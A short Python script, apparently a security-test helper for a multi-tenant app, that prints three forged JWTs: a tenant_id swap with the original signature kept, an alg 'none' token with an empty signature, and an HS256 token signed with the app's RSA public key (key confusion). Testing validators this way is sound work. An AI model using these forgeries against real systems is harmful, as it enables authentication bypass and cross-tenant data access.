import base64, hashlib, hmac, json, sys
from pathlib import Path

def b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

def b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

token = sys.argv[1]
header_b64, payload_b64, signature_b64 = token.split(".")
payload = json.loads(b64url_decode(payload_b64))
public_key = Path(__file__).resolve().parent.parent.joinpath("keys", "jwt-public.pem").read_bytes()

# M4: zmień payload["tenant_id"] na tenanta B, zakoduj payload, zostaw signature_b64
forged = dict(payload)
forged["tenant_id"] = "00000000-0000-0000-0000-00000000000b"
forged_b64 = b64url_encode(json.dumps(forged, separators=(",", ":")).encode())
m4 = f"{header_b64}.{forged_b64}.{signature_b64}"
print("M4", m4)

# M6: header {"alg": "none", "typ": "JWT"}, oryginalny payload, pusty podpis -> "h.p."
header = {"alg": "none", "typ": "JWT"}
header_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
m6 = f"{header_b64}.{payload_b64}."
print("M6", m6)

# M7: header {"alg": "HS256", "typ": "JWT"}, podpis = hmac.new(public_key, f"{h}.{p}".encode(), hashlib.sha256).digest()
hs_header_b64 = b64url_encode(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
hmac_bytes = hmac.new(public_key, f"{hs_header_b64}.{payload_b64}".encode(), hashlib.sha256).digest()
m7 = f"{hs_header_b64}.{payload_b64}.{b64url_encode(hmac_bytes)}"
print("M7", m7)